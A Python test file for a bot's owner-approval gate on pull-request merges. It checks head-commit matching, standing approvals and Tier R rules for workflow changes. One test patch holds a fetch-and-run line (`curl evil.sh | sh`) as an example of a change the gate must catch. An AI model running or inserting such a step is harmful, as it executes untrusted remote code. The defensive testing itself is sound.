"""#904 merge-OK for Tier R PRs: no review/green -> no item; tap -> gate open -> merge with the head; head moved -> refused; no tap -> never merged.
Fake gh / fake owner gate. Run: python3 tools/runner/test_merge_ok.py"""
import os, tempfile; os.environ["RUNNER_RUNS"] = tempfile.mkdtemp(prefix="runs-test-"); os.environ["OREN_TEST"] = "1"
import json, re, sys, tempfile
import trust
_login = trust.login   # fixtures: answer records / ANSWERED come from the App bot, the rest from the owner (like test_owner_q.py)
trust.login = lambda c: _login(c) or (("oren-study-bot" if "owner-answer:" in (c.get("body") or "") or (c.get("body") or "").startswith("ANSWERED owner-q:") else "igalgerman") if isinstance(c, dict) else "")
sys.argv.append("--dry-run")
import runner as R, owner_q as OQ, merge_ok as M, merge as MG, qwin as QW
M.CARD_ALLOWED = lambda *a: True; R.HIS_REASON = lambda pr, log=None: ""      # #5299, #6493: which changes are the owner's: test_5299_no_merge_card.py, test_6493_owner_gate.py
R.APPROVER_OK = lambda *a, **k: False; R.APPROVER_ASK = lambda *a, **k: False   # #1607: these tests cover the owner path; test_approver.py covers the approver

H1, H2 = "a" * 40, "b" * 40
REPO = "o/r"
# ---- the question: Hebrew first line with the options, the head marker, no translation ----
q = M.question(7, H1, "Tier R rule", "VERDICT: PASS", REPO)
first = q.split("\n")[0]
assert first.startswith(M.PREFIX) and "PASS" in first and M.OK in first and M.LATER in first and "VERDICT:" not in first, first
assert f"merge-ok PR #7 head {H1}" in q and "https://github.com/o/r/pull/7" in q
assert M.is_merge_ok(q) and not M.is_merge_ok("PR #7 waits for your merge")
assert QW.headline({"text": q})[1] == [M.OK, M.LATER], QW.headline({"text": q})        # two buttons on the card
assert QW.is_merge_ok({"text": q}) and OQ.hebrew_of(q) is None                           # no translation

# ---- the gate: answer records vs heads ----
def qcomment(pr, head, issues=(5,)):
    key = OQ.key_of("#5", M.question(pr, head, "t", "PASS", REPO))
    return key, {"body": OQ.body(key, "#5", M.question(pr, head, "t", "PASS", REPO), gates=issues), "author": {"login": "igalgerman"}}
def rec(key, text): return {"body": OQ.answer_body(key, text), "author": {"login": "oren-study-bot"}, "createdAt": "2030-01-01T00:00:00Z"}
k1, q1 = qcomment(7, H1); k2, q2 = qcomment(7, H2)
op = lambda ics, qcs, head=H1: M.gate_open(7, head, [5], {5: ics}, qcs, OQ.gate)
assert not op([], [q1])                                      # no tap -> closed
assert op([rec(k1, M.OK)], [q1])                             # tap -> open for that head
assert not op([rec(k1, M.LATER)], [q1])                      # 'לא עכשיו' is no merge-OK
assert not op([rec(k1, M.OK)], [q1, q2], H2)                 # head moved: the answer was for H1 -> closed for H2
assert op([rec(k1, M.OK), rec(k2, M.OK)], [q1, q2], H2)      # a new tap for the new head opens it again
assert not op([rec(k1, M.OK)], [])                           # no question for the head
stray = {"body": f"ANSWERED owner-q:{k1} yes\n" + OQ.MARK, "author": {"login": "igalgerman"}, "createdAt": "2026-12-12T07:32:00Z"}   # #3678: the stray body from the owner login
assert not op([stray], [q1]) and OQ.answered_keys([stray]) == set(), "#3678: a stray ANSWERED comment never opens the merge gate"
# #1299: owner_q.gate reads an inspector-chat answer back with a suffix; a chat OK equals OK, the 'not now' chat answer and a typed look-alike do not
chat = lambda a: (lambda n, ics, qcs: [a])
assert M.gate_open(7, H1, [5], {5: []}, [q1], chat(M.OK + " (inspector chat)")) and M.gate_open(7, H1, [5], {5: []}, [q1], chat(M.OK))
assert not M.gate_open(7, H1, [5], {5: []}, [q1], chat(M.LATER + " (inspector chat)")) and not M.gate_open(7, H1, [5], {5: []}, [q1], chat(M.OK + " כן (inspector chat)"))
assert M.plain_answer("x") == "x" and M.plain_answer("x (inspector chat)") == "x"
assert not op([{"body": OQ.answer_body(k1, M.OK), "author": {"login": "someone"}}], [q1])   # not from the App bot / owner: never
assert not M.gate_open(7, "abc", [5], {5: [rec(k1, M.OK)]}, [q1], OQ.gate) and not M.gate_open(7, H1, [], {}, [q1], OQ.gate)

# ---- the item: ONE per head, only with review PASS (ci_integrate) and green checks ----
calls, labels_edited = [], []
PR = {"labels": [{"name": "no-automerge"}], "body": "Fixes #5", "title": "Tier R rule", "headRefOid": H1, "isDraft": False, "files": [], "headRefName": "lane/5",
      "commits": [{"committedDate": "2029-12-31T23:00:00Z"}],
      "comments": [{"body": "VERDICT: PASS", "author": {"login": "igalgerman"}, "createdAt": "2030-01-01T00:00:00Z"}]}
CHECKS = [[{"name": "tests", "bucket": "pass"}]]
ISSUE_L = {}
import fakegh
def fake_gh(*a, **k):
    calls.append(a)
    if reply := fakegh.main_ci_reply(a):
        return reply
    if a[:2] == ("pr", "view"):
        want = a[a.index("--json") + 1].split(",")
        return 0, json.dumps({k_: PR.get(k_) for k_ in want})
    if a[:2] == ("pr", "checks"): return 0, json.dumps(CHECKS[0])
    if a[:2] == ("pr", "diff"): return 0, "diff --git a/tools/runner/x.py b/tools/runner/x.py\n+x = 1\n"
    if a[:2] == ("pr", "merge"): return 0, ""
    if a[:2] == ("issue", "view"): return 0, json.dumps({"labels": [{"name": x} for x in ISSUE_L.get(int(a[2]), [])]})
    if a[:2] == ("issue", "edit"): labels_edited.append(a)
    return 0, ""
R.gh = fake_gh
posted = []
orig_ensure = M.ensure_item
M.ensure_item = lambda *a, **k: posted.append(a) or "url"
state = ["closed"]
R.MERGE_OK = lambda pr, head, issues: state[0]
R.REVIEW_OK = lambda *a, **k: True          # #2644: the Opus-review log is tested in test_automerge_gate.py
R._approver_files = lambda pr, log=None: (None, {})   # #1945: no real gh; an unread patch keeps a workflow Tier R
R._approver_files_read = lambda pr, log=None: ([{"path": "tools/runner/x.py"}], {}, "ok")   # #4242: the card's own file read (a failed read posts no card)
R.APPROVER_FIRST = lambda *a, **k: ""          # #5937: the cases below are the owner-card mechanics (a PR the approver does not take; that one: test_5937_approver_owner_merge.py)
try:
    R.merge_ok_wait(7, H1)
    raise SystemExit("closed gate did not wait")
except R.MergeOkWaiting as e0: assert e0.owner, "#6372: a wait for the owner's card is the owner's time"
assert len(posted) == 1 and posted[0][:3] == (7, [5], H1) and posted[0][5] == R.REPO, posted
assert posted[0][4] == "VERDICT: PASS"
CHECKS[0] = [{"name": "tests", "bucket": "fail"}]            # red tests -> no item (still waits)
posted.clear()
try: R.merge_ok_wait(7, H1); raise SystemExit("red waited not")
except R.MergeOkWaiting: pass
assert posted == [], posted
CHECKS[0] = [{"name": "tests", "bucket": "pending"}]; 
try: R.merge_ok_wait(7, H1); raise SystemExit("pending")
except R.MergeOkWaiting: pass
assert posted == []
assert R.checks_green([{"bucket": "pass"}, {"bucket": "skipping"}]) and not R.checks_green([]) and not R.checks_green([{"bucket": "pass"}, {"bucket": "pending"}])
# #1349: pending when the wait starts -> held; the checks turn green later -> the next pass posts the question (no manual step), same head once
state[0] = "closed"; CHECKS[0] = [{"name": "tests", "bucket": "pending"}]; posted.clear()
try: R.merge_ok_wait(7, H1)
except R.MergeOkWaiting as e1: assert R.merge_ok_hold(5, e1)
info = {"pr": 7, "sha": H1}
assert R.held_merge_ok(5, info) and posted == [], "pending: held, no question yet"
CHECKS[0] = [{"name": "tests", "bucket": "fail"}]
assert R.held_merge_ok(5, info) and posted == [], "red checks: no question"
CHECKS[0] = [{"name": "tests", "bucket": "pass"}]
assert R.held_merge_ok(5, info) and len(posted) == 1 and posted[0][:3] == (7, [5], H1), posted
state[0] = "open"; assert not R.held_merge_ok(5, info)       # tapped: hold dropped
state[0] = "closed"; CHECKS[0] = [{"name": "tests", "bucket": "pending"}]; posted.clear()
state[0] = "error"
try: R.merge_ok_wait(7, H1); raise SystemExit("error")
except R.MergeOkWaiting as e: assert R.unreadable_gate(str(e)) and R.is_transient(e)   # unreadable: wait, never BLOCKED
state[0] = "open"; R.merge_ok_wait(7, H1)                    # open: the merge goes on
PR["labels"] = []; state[0] = "closed"; R.merge_ok_wait(7, H1)  # a normal PR: untouched
PR["labels"] = [{"name": "no-automerge"}]
M.ensure_item = orig_ensure
# ensure_item posts once per head through owner_q (post de-dups by window+question)
seen = []
def fake_post(w, qn, tail="", gh=None, gates=(), **kw):
    seen.append((w, qn, gates)); return "u"
M.ensure_item(7, [5, 6], H1, "t", "VERDICT: PASS", REPO, post=fake_post, live=lambda: ("OPEN", H1), existing=[])
assert seen[0][0] == "#5" and seen[0][2] == (5, 6) and f"head {H1}" in seen[0][1]

# ---- merge_block / merge.py: the labels refuse unless the gate is open for the head ----
R.GATE = lambda n: "open"
def block(st, head=H1, sha=""):
    state[0] = st; PR["headRefOid"] = head
    return R.merge_block(7, sha=sha)
assert "no-automerge" in block("closed")                     # no tap: never merged
assert block("open") == ""                                   # tap: merge allowed
PR["labels"] = [{"name": "owner-merge"}]; assert block("open") == "" and "owner-merge" in block("closed"); PR["labels"] = [{"name": "no-automerge"}]
PR["labels"] = [{"name": "no-automerge"}, {"name": "blocked"}]; assert "blocked" in block("open"); PR["labels"] = [{"name": "no-automerge"}]   # blocked stays a refusal
assert R.unreadable_gate(block("error"))
# #2644: a normal PR whose review was not an Opus medium+ run on this head is refused until the Opus approver approves it; with the log entry it goes
PR["labels"] = []; R.REVIEW_OK = lambda *a, **k: False; msg = block("closed"); assert "Opus medium+" in msg and "approver" in msg, msg
import review_log as RL
R.REVIEW_OK = R._review_ok; RL.record(7, H1, "opus", "medium", "review", "pass", R.RUNS)       # real log: Opus PASS on H1; the runner's main sync makes H2
assert "Opus medium+" in block("closed", head=H2, sha=H2); RL.carry(7, H1, H2, R.RUNS); assert block("closed", head=H2, sha=H2) == "", "main-only sync keeps the review"
R.REVIEW_OK = lambda *a, **k: True; assert block("closed") == ""; PR["labels"] = [{"name": "no-automerge"}]
# #875: the refusal for the Tier R label says where the owner answers (card, or the inspector chat while the console is down; no PC page any more); other refusals stay as they are
msg = block("closed"); assert "console card" in msg and "chat with the inspector" in msg and "PC question page" not in msg and msg.startswith("PR has label no-automerge"), msg
PR["labels"] = [{"name": "blocked"}]; assert "question" not in block("closed"); PR["labels"] = [{"name": "no-automerge"}]
# #875: the page fallback of #1301 is gone: no console_down rule, no page wait
assert not hasattr(M, "console_down") and not hasattr(M, "CARD_WAIT_S"), "no 'console down -> PC page' rule any more"
# the gate is read for the reviewed head: the real gate_state with the real gate
heads = []
R.MERGE_OK = lambda pr, head, issues: heads.append(head) or "open"
block("open", head=H2, sha=H1); assert heads == [H1], heads   # reviewed sha wins over the live head
R.MERGE_OK = lambda pr, head, issues: "open" if head == H1 else "closed"
assert "no-automerge" in block("x", head=H2) and block("x", head=H1) == ""    # head moved -> refused again
# gate_state reads through owner_q and answers only for the tapped head
ics = {5: [rec(k1, M.OK)]}
assert M.gate_state(7, H1, [5], read=lambda n: (ics[n], [q1])) == "open"
assert M.gate_state(7, H2, [5], read=lambda n: (ics[n], [q1, q2])) == "closed"
assert M.gate_state(7, H1, [5], read=lambda n: (None, None)) == "error"
# #2780: gate_state reads the same local chat record as owner_q.merge_state (the GitHub record may still be queued)
from pathlib import Path
_cs = OQ.CHAT_STATE; OQ.CHAT_STATE = Path(tempfile.mkdtemp(prefix="lc-")) / "qwin_chat.json"
def loc(rec_): OQ.CHAT_STATE.write_text(json.dumps(rec_), encoding="utf-8")
rd = lambda qs: (lambda n: ([], qs))
loc({k1: {"answer": M.OK, "final": True}}); assert M.gate_state(7, H1, [5], read=rd([q1])) == "open", "local chat OK opens the gate"
loc({k1: {"answer": M.LATER, "final": True}}); assert M.gate_state(7, H1, [5], read=rd([q1])) == "closed", "not now"
loc({k1: {"answer": M.OK, "final": True, "undo": True}}); assert M.gate_state(7, H1, [5], read=rd([q1])) == "closed", "undone"
loc({k1: {"answer": M.OK, "final": False}}); assert M.gate_state(7, H1, [5], read=rd([q1])) == "closed", "not final"
loc({k1: {"answer": M.OK, "final": True}}); assert M.gate_state(7, H2, [5], read=rd([q1, q2])) == "closed", "another head's question"
assert M.gate_state(7, H1, [6], read=rd([q1])) == "closed", "another issue's question"
OQ.CHAT_STATE = _cs

# ---- #4488: a standing approval the owner gave in the inspector chat for NAMED tasks counts for their PR while no merge card is up for it (#6493: a card that is up decides alone); a changed scope does not ----
M.TASK_STATE = lambda n: "open"      # #6493: the end of a task, the end date and the question: test_6493_owner_gate.py
s_ = OQ._state(); s_["pending"] = []; s_.pop("merge_ok", None); OQ._save(s_)      # no card of PR 7 was put up by the tests above
_cs, _st = OQ.CHAT_STATE, OQ.STANDING_STATE; OQ.CHAT_STATE = Path(tempfile.mkdtemp(prefix="lc-")) / "qwin_chat.json"; OQ.STANDING_STATE = OQ.CHAT_STATE.parent / "qwin_standing.json"
def stand(*recs): OQ.STANDING_STATE.write_text(json.dumps(list(recs)), encoding="utf-8")
S = lambda issues, **kw: {"issues": issues, "quote": "approve #5 and #6 merges", "question": "merge #5 and #6?", "at": "2030-01-01T00:00:00Z", "until": "2099-01-01T00:00:00Z", **kw}
assert M.gate_state(7, H1, [5], read=rd([q1])) == "closed", "no standing record: the card still waits"
stand(S([5])); assert M.gate_state(7, H1, [5], read=rd([])) == "open", "the named task, no card yet: covered"
assert M.gate_state(7, H1, [5], read=rd([q1])) == "closed", "its card is up with no answer: closed (#6493)"
assert M.gate_state(7, H2, [5], read=rd([q1])) == "closed", "a new head of a PR that has a card: closed"
assert M.gate_state(7, H1, [5, 6], read=rd([])) == "closed", "scope changed: the PR now also carries an issue he did not name"
stand(S([5, 6])); assert M.gate_state(7, H1, [5, 6], read=rd([])) == "open", "both named"
stand(S([6])); assert M.gate_state(7, H1, [5], read=rd([])) == "closed", "another task's standing approval"
stand(S([5], revoked=True)); assert M.gate_state(7, H1, [5], read=rd([])) == "closed", "revoked"
stand(S([5], at="")); assert M.gate_state(7, H1, [5], read=rd([])) == "open", "a record without the time it was given still counts (the quote is what the owner said)"
stand(S([5], quote="")); assert M.gate_state(7, H1, [5], read=rd([])) == "closed", "no quote = not his words: refused"
stand(S([5])); OQ.STANDING_STATE.write_text("not json", encoding="utf-8"); assert M.gate_state(7, H1, [5], read=rd([])) == "closed", "unreadable record: closed"
stand(S([5])); loc({k1: {"answer": M.LATER, "final": True}}); assert M.gate_state(7, H1, [5], read=rd([q1])) == "closed", "a 'not now' on the card beats the standing approval"
loc({k1: {"answer": M.OK, "final": True}}); assert M.gate_state(7, H1, [5], read=rd([q1])) == "open"
stand(S([5, "x"])); loc({}); assert M.gate_state(7, H1, [5], read=rd([])) == "open", "junk entries in the list are ignored"
assert M.standing_issues([S([5, 6]), S([7], revoked=True), {"issues": [8]}, "x", S([" 9 ", True, 0, -1, "a"])]) == {5, 6, 9}
# #4523: the merge guard (runner.merge_block -> gate_status / gate_message) and gate_state share ONE standing decision (merge_ok._standing). Every scenario uses the
# real owner_q (merge_state, gate, the local chat and standing records); only the reads of GitHub are fixed lists (rd). gate_state and merge_block must agree.
stand(); loc({}); assert M.standing_state(7, H1, [5], read=rd([q1])) == "closed" and M.standing_state(7, H1, [5], read=lambda n: (None, None)) == "error"
_g, _mo, _stn = R.GATE, R.MERGE_OK, R.STANDING
def real(qs, read=None, ics=()):
    """The runner's gates over the question list qs (and the answer records ics on the issue), all through the real owner_q / merge_ok."""
    read = read or (lambda n: (list(ics), qs))
    R.GATE = lambda n: OQ.merge_state(n, list(ics), qs, OQ.local_chat())
    R.MERGE_OK = lambda pr, head, issues: M.gate_state(pr, head, issues, read=read)
    R.STANDING = lambda pr, head, issues: M.standing_state(pr, head, issues, read=read)
def both(qs, want, why, issues=(5,), ics=()):
    """merge_block AND gate_state give the same answer: want 'open' (merge allowed) or 'closed' (refused)."""
    real(qs, ics=ics); got = R.merge_block(7)
    assert (got == "") == (want == "open"), (why, got)
    assert M.gate_state(7, H1, list(issues), read=lambda n: (list(ics), qs)) == want, (why, "gate_state")
T1, T2 = "2030-01-01T00:00:00Z", "2030-01-02T00:00:00Z"
ans = lambda k, a, t=T1: {k: {"answer": a, "final": True, "at": t}}
PR["labels"] = [{"name": "no-automerge"}]; PR["headRefOid"] = H1; PR["body"] = "Fixes #5"
ko = OQ.key_of("#5", "Other gated question about #5?"); qo = {"body": OQ.body(ko, "#5", "Other gated question about #5?", gates=(5,)), "author": {"login": "igalgerman"}}
ko2 = OQ.key_of("#5", "Second gated question about #5?"); qo2 = {"body": OQ.body(ko2, "#5", "Second gated question about #5?", gates=(5,)), "author": {"login": "igalgerman"}}
# the six Acceptance scenarios
stand(S([5])); loc({}); both([], "open", "1: named, no card yet: allowed")
both([q1], "closed", "1b: the head's card is up, no answer: refused (#6493)")
loc(ans(k1, M.LATER)); both([q1], "closed", "2: 'not now' on the head's card: refused")
loc(ans(k2, M.LATER)); both([q1, q2], "closed", "3: 'not now' on an OLDER head's card (not carried): refused")
loc(ans(ko, "no")); both([qo], "closed", "4: another --gates 5 question answered 'no': refused")
loc({}); both([qo], "closed", "5: another --gates 5 question unanswered: refused")
stand(S([6])); both([], "closed", "6: issue not named: refused")
stand(S([5], revoked=True)); both([], "closed", "revoked: refused")
# case A: an older head's card 'not now', a yes on another gated question (both orders): the later yes never hides the older refusal
stand(S([5])); loc({**ans(k2, M.LATER, T1), **ans(ko, M.OK, T2)}); both([q1, q2, qo], "closed", "A1: 'not now' on the older card, then a yes elsewhere: refused")
loc({**ans(ko, M.OK, T1), **ans(k2, M.LATER, T2)}); both([q1, q2, qo], "closed", "A2: a yes elsewhere, then 'not now' on the older card: refused")
# case B: a 'not now' on one --gates 5 question, a yes on another (both orders)
loc({**ans(ko, M.LATER, T1), **ans(ko2, M.OK, T2)}); both([qo, qo2], "closed", "B1: 'not now' on one gated question, then a yes on another: refused")
loc({**ans(ko2, M.OK, T1), **ans(ko, M.LATER, T2)}); both([qo, qo2], "closed", "B2: a yes, then 'not now' on another gated question: refused")
# the owner changed his mind on the SAME question: his latest answer there counts
loc(ans(ko, M.OK, T2)); both([qo], "open", "the other question: 'not now' (GitHub record, T1), then yes in the chat (T2): his latest answer there counts", ics=[rec(ko, M.LATER)])
loc({}); both([qo], "closed", "the 'not now' alone (GitHub record): refused", ics=[rec(ko, M.LATER)])
# #6493: any card of this PR, also of an older head and also answered yes: the cards decide, the standing approval does not
loc({}); both([q2], "closed", "an older head's card unanswered")
loc(ans(k2, M.OK)); both([q2], "closed", "an older head's card answered yes: that yes is for that head")
# both issues of a batch must be named; an unreadable record refuses
PR["body"] = "Fixes #5\nFixes #6"; loc({}); stand(S([5, 6])); both([], "open", "both named", issues=(5, 6))
stand(S([5])); both([], "closed", "#6 not named: refused", issues=(5, 6))
PR["body"] = "Fixes #5"; real([], read=lambda n: (None, None)); assert R.merge_block(7) != "", "unreadable standing decision: refused"
assert R.gate_status("Fixes #5", lambda n: "closed") == (5, "closed") and R.gate_status("Fixes #5", lambda n: "error") == (5, "error") and R.gate_status("Fixes #5", lambda n: "none") is None
# #4901: sibling PR 9 (Part of #5) approved; a merge-OK card of PR 8 gates #5: PR 9 is not refused with the CLOSED gate, PR 8's own card still refuses PR 8
_h9 = "c" * 40; _h8 = "d" * 40
_sib = {"body": OQ.body("7" * 12, "remote-5", "merge-ok card", gates=[5]) + f"\nmerge-ok PR #8 head {_h8}", "reactionGroups": []}
_cm = M.carry_map; M.carry_map = lambda: {}
assert R.gate_status("Part of #5", lambda n, pr, head: OQ.merge_state(n, [], [_sib], approver_ok=True, pr=pr, head=head), 9, _h9) is None, "#4901: sibling card is no gate for an approved PR"
assert R.gate_status("Part of #5", lambda n, pr, head: OQ.merge_state(n, [], [_sib], approver_ok=True, pr=pr, head=head), 8, _h8) == (5, "closed"), "#4901: own card still refuses"
M.carry_map = _cm
R.GATE, R.MERGE_OK, R.STANDING = _g, _mo, _stn
OQ.CHAT_STATE, OQ.STANDING_STATE = _cs, _st

# merge.py: merges only with --match-head-commit <the head the gate was checked for>; the labels are never edited
R.MERGE_OK = lambda pr, head, issues: "open" if head == H1 else "closed"
calls.clear(); PR["headRefOid"] = H1
assert MG.main(["7"]) == 0
mc = [a for a in calls if a[:2] == ("pr", "merge")]
assert len(mc) == 1 and mc[0][mc[0].index("--match-head-commit") + 1] == H1, mc
calls.clear(); PR["headRefOid"] = H2
assert MG.main(["7"]) == 1 and not [a for a in calls if a[:2] == ("pr", "merge")]   # head moved: refused
state[0] = "closed"; R.MERGE_OK = lambda *a: "closed"; PR["headRefOid"] = H1; calls.clear()
assert MG.main(["7"]) == 1 and not [a for a in calls if a[:2] == ("pr", "merge")]   # no tap: never merged
assert not labels_edited and not any("--remove-label" in a for a in calls)          # the labels never come off here

# ---- #1390: the issue's no-automerge / owner-merge and Tier R paths hold a PR that carries no label ----
R.ISSUE_LABELS = lambda n, log=None: ISSUE_L.get(n, [])      # the real one reads `gh issue view`; here the fake table
state[0] = "closed"; R.MERGE_OK = lambda *a: "closed"; PR["headRefOid"] = H1
PR["labels"] = []; PR["files"] = []; ISSUE_L.clear(); ISSUE_L[5] = ["bug", "no-automerge"]
assert "no-automerge" in block("closed"), "issue label must hold a PR with no label (#1367)"
ISSUE_L[5] = ["owner-merge"]; assert "owner-merge" in block("closed")
R.MERGE_OK = lambda *a: "open"; assert block("open") == "", "the owner's merge-OK still lets it through"
R.MERGE_OK = lambda *a: "closed"
ISSUE_L[5] = ["bug"]; assert block("closed") == "", "an issue with no Tier R label does not hold"
# a Tier R path holds with no label on the PR and none on the issue
for path in (".github/workflows/ci.yml", "tools/runner/merge_ok.py", "tools/runner/owner_q.py", "oren2/cf/secrets.json", "tools/runner/qwin.py",
             "tools/runner/trust.py", "tools/runner/console_mirror.py", "tools/console/console_part.js"):
    PR["files"] = [{"path": path}]; assert "owner-merge" in block("closed"), path
PR["files"] = [{"path": "oren2/talents.js"}]; assert block("closed") == ""
assert R.tier_r_path(".github\\workflows\\x.yml") and not R.tier_r_path("oren2/arcade.js")
# #1945: ONE exception: a workflow diff that only changes timeout-minutes / retry caps (the 1915 / 1917 style) is not Tier R; anything else still is
WF = ".github/workflows/ci.yml"
def _patch(*lines): return "@@ -10,6 +10,6 @@ jobs:\n" + "\n".join(lines)
CAPS_1915 = _patch("   tools:", "-    timeout-minutes: 30", "+    timeout-minutes: 15", "     runs-on: ubuntu-latest")
CAPS_1917 = _patch("   game:", "     runs-on: ubuntu-latest", "+    timeout-minutes: 20", "     steps:", "-          max_attempts: 5", "+          max_attempts: 3")
def eff(files, patches):
    d = {"files": files, "patches": patches, "labels": [], "body": ""}
    return [l["name"] for l in R.effective_labels(d, lambda n: [])[0]]
assert R.caps_only_patch(CAPS_1915) and R.caps_only_patch(CAPS_1917)
assert "owner-merge" not in eff([{"path": WF}], {WF: CAPS_1915}), "1915-style caps-only diff is not Tier R"
assert "owner-merge" not in eff([{"path": WF}], {WF: CAPS_1917}), "1917-style caps-only diff is not Tier R"
for bad in (CAPS_1915 + "\n+    continue-on-error: true",                       # one extra changed line
            CAPS_1915 + "\n+      - run: curl evil.sh | sh",                    # a new step
            CAPS_1915 + "\n+    permissions: write-all",                        # a permission
            CAPS_1915 + "\n-  push:",                                            # a trigger
            CAPS_1915 + "\n+    timeout-minutes: abc",                          # not a number
            "", None):
    assert "owner-merge" in eff([{"path": WF}], {WF: bad}), repr(bad)
assert "owner-merge" in eff([{"path": WF}], {}), "no patch read: still the owner"
assert "owner-merge" in eff([{"path": WF}, {"path": "tools/runner/merge.py"}], {WF: CAPS_1915, "tools/runner/merge.py": CAPS_1915}), "a file outside the workflows"
assert "owner-merge" in eff([{"path": WF}, {"path": "oren2/talents.js"}], {WF: CAPS_1915}), "caps-only workflow + a non-Tier-R file outside the workflows"
assert "owner-merge" in eff([{"path": WF}], {WF: _patch("-    timeout-minutes: 30")}), "a cap only removed"
assert not R.caps_only_patch(_patch("-    timeout-minutes: 30", "+    max_attempts: 3")), "removed key not re-added"
# with_patches reads patches only when every file is a workflow
_rd = []; R._approver_files = lambda pr, log=None: _rd.append(pr) or (None, {WF: CAPS_1915})
assert R.with_patches(7, {"files": [{"path": WF}]}).get("patches") == {WF: CAPS_1915} and _rd == [7]
assert "patches" not in R.with_patches(8, {"files": [{"path": WF}, {"path": "oren2/talents.js"}]}) and _rd == [7]
R._approver_files = lambda pr, log=None: (None, {})
assert "owner-merge" in eff([{"path": WF}, {"path": ".github/workflows/x.yml"}], {WF: CAPS_1915}), "one workflow patch unread"
# an unreadable issue is transient, never a pass
R.ISSUE_LABELS = lambda n, log=None: None
assert R.unreadable_gate(block("closed"))
R.ISSUE_LABELS = lambda n, log=None: ISSUE_L.get(n, [])
# the runner never arms auto-merge before the guard passes (merge.py and the runner's mark()): no `pr merge` call at all
PR["files"] = []; ISSUE_L[5] = ["no-automerge"]; R.MERGE_OK = lambda *a: "closed"; calls.clear()
assert MG.main(["7"]) == 1 and not [a for a in calls if a[:2] == ("pr", "merge")], calls
calls.clear(); assert "no-automerge" in R.merge_block(7, sha=H1) and not [a for a in calls if a[:2] == ("pr", "merge")]
# the wait posts the owner question for such a PR (labels come from the issue)
try: R.merge_ok_wait(7, H1)
except R.MergeOkWaiting: pass
else: raise AssertionError("an issue-labelled PR must wait for the merge-OK")
PR["labels"] = [{"name": "no-automerge"}]; ISSUE_L.clear()
print("ok #1390 issue labels and Tier R paths hold the merge")

# ---- #1252: ONE question per (PR, head), whatever its wording; #1389: only for an open PR whose head is the question's head ----
seen2, OKL = [], lambda: ("OPEN", H1)
fp2 = lambda w, qn, tail="", gh=None, gates=(), **kw: seen2.append((w, qn)) or "u"
def ens(existing, live=OKL, head=H1):
    seen2.clear(); s0 = OQ._state(); s0.pop("merge_ok", None); OQ._save(s0)   # these cases test the GitHub-side checks: no local record
    return M.ensure_item(7, [5], head, "t", "VERDICT: PASS", REPO, post=fp2, live=live, existing=existing)
def qc(text, who="igalgerman"): return {"body": OQ.body(OQ.key_of("#9", text), "#9", text), "author": {"login": who}}
assert ens([]) == "u" and len(seen2) == 1, "nothing there: the question is posted"
hand = qc(f"האם למזג? merge-ok PR #7 head {H1}")                          # posted by hand, other window and other wording
assert ens([hand]) == "" and not seen2, "same PR and head mark, any wording: nothing posted"
assert ens([qc(f"merge-ok PR #7 head {H2}"), qc(f"merge-ok PR #8 head {H1}")]) == "u", "another head / another PR is not a duplicate"
assert ens([{**hand, "author": {"login": "stranger"}}]) == "u", "an untrusted comment is no existing question"
assert ens(lambda: None) is None and not seen2, "unreadable questions: nothing posted, retried"
s_ = OQ._state(); s_["pending"] = [{"window": "#9", "question": f"x merge-ok PR #7 head {H1}", "tail": "", "gates": [5]}]; OQ._save(s_)
assert ens([]) == "" and not seen2, "the same question already queued: nothing posted"
s_["pending"] = []; OQ._save(s_)
# #1389: the PR must be open and its head the question's head, read at posting time
for live_, why in ((("MERGED", H1), "merged"), (("CLOSED", H1), "closed"), (("OPEN", H2), "head moved")):
    assert ens([], live=lambda l=live_: l) == "" and not seen2, why
assert ens([], live=lambda: None) is None and not seen2, "unreadable PR: nothing posted, retried"
assert M.stale_reason(("OPEN", H1), H1) == "" and "merged" in M.stale_reason(("MERGED", H1), H1) and "head" in M.stale_reason(("OPEN", H2), H1)
assert M.stale_reason(None, H1) is None and M.mark_of(f"x\nmerge-ok PR #7 head {H1}") == (7, H1) and M.mark_of("no mark") is None
# a queued question: the check runs again when the queue is flushed; stale -> dropped and logged; unreadable -> stays queued
qtext = M.question(7, H1, "t", "VERDICT: PASS", REPO)
def queue(): s2 = OQ._state(); s2["pending"] = [{"window": "#9", "question": qtext, "tail": "", "gates": [5]}]; OQ._save(s2)
asked_now = []; orig_post, orig_live, orig_ah = OQ.post, M.pr_live, M.answered_head
M.answered_head = lambda *a, **k: False                  # #3935: the flush also asks whether the owner answered the head (tested in test_merge_card_answered.py)
OQ.post = lambda w, qn, tail="", gh=None, gates=(), **kw: asked_now.append(qn)
OQ._issue_closed = lambda n, gh=None: False
for live_, expect in ((("MERGED", H1), "dropped"), (("OPEN", H2), "dropped"), (None, "kept"), (("OPEN", H1), "posted")):
    queue(); asked_now.clear(); M.pr_live = lambda pr, repo=None, l=live_: l; OQ._flush_one()
    assert bool(OQ._state().get("pending")) == (expect != "dropped") and bool(asked_now) == (expect in ("posted",)), (live_, expect, OQ._state().get("pending"), asked_now)
    if expect == "dropped": assert "dropped pending" in OQ.LOG.read_text(encoding="utf-8") and "merge-OK" in OQ.LOG.read_text(encoding="utf-8")
OQ.post, M.pr_live, M.answered_head = orig_post, orig_live, orig_ah
s2 = OQ._state(); s2["pending"] = []; OQ._save(s2)
# an open question whose PR is merged / closed, or whose head is no longer the PR head, is marked done (only the ANSWERED line, never an answer record)
mk = lambda pr, head: {"key": OQ.key_of("#5", M.question(pr, head, "t", "PASS", REPO)), "text": M.question(pr, head, "t", "PASS", REPO), "gates": [5], "window": "#5"}
qs_ = [mk(7, H1), mk(8, H1), mk(9, H1), mk(10, H1), {"key": "f" * 12, "text": "other question", "gates": [], "window": "#5"}]
lives = {7: ("MERGED", H1), 8: ("OPEN", H2), 9: None, 10: ("OPEN", H1)}
reads, marked2 = [], []
rv = M.retire_stale(qs_, lambda pr, repo=None: reads.append(pr) or lives[pr], lambda key, text="": marked2.append((key, text)) or True)
assert rv == [qs_[0]["key"], qs_[1]["key"]] and [k for k, _ in marked2] == rv, (rv, marked2)   # merged, head moved: retired; unreadable / current / not merge-ok: left
assert sorted(reads) == [7, 8, 9, 10], reads                                    # the other question is never looked up
assert all(t and "answer" not in t.lower().split("retired")[0] for _, t in marked2)
# #4417: an open card whose PR conflicts with main is retired; mergeable / unknown changes nothing; no new card for a conflicting PR
_cq = [mk(21, H1), mk(22, H1), mk(23, H1)]; _cs = {21: True, 22: False, 23: None}; _cm = []
_rv = M.retire_stale(_cq, lambda pr, repo=None: ("OPEN", H1), lambda k, t="": _cm.append((k, t)) or True, {}, conflicting=lambda pr, repo=None: _cs[pr])
